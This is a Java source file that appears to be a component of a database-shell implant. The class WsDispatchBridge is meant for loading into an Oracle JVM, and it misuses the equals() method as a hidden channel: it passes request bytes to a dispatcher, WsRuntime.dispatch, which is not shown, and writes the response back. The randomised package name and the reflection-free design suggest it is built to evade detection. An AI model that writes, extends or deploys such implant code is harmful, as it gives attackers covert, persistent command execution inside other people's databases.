package zq7kx;

import java.io.ByteArrayOutputStream;

/**
 * Direct (non-reflective) request bridge used by database-shell hosts such as the
 * Oracle JVM loader. The loader creates an instance and invokes the virtual
 * {@link #equals(Object)} method with the request bytes and then with an output
 * buffer, avoiding reflection/MethodHandle APIs that differ between JVM versions.
 */
public class WsDispatchBridge {
    private byte[] response;

    public WsDispatchBridge() {
    }

    public boolean equals(Object value) {
        if (value instanceof byte[]) {
            response = WsRuntime.dispatch((byte[]) value);
            return true;
        }
        if (value instanceof ByteArrayOutputStream) {
            ByteArrayOutputStream out = (ByteArrayOutputStream) value;
            if (response != null && response.length > 0) {
                out.write(response, 0, response.length);
            }
            return true;
        }
        return this == value;
    }

    public int hashCode() {
        return System.identityHashCode(this);
    }
}
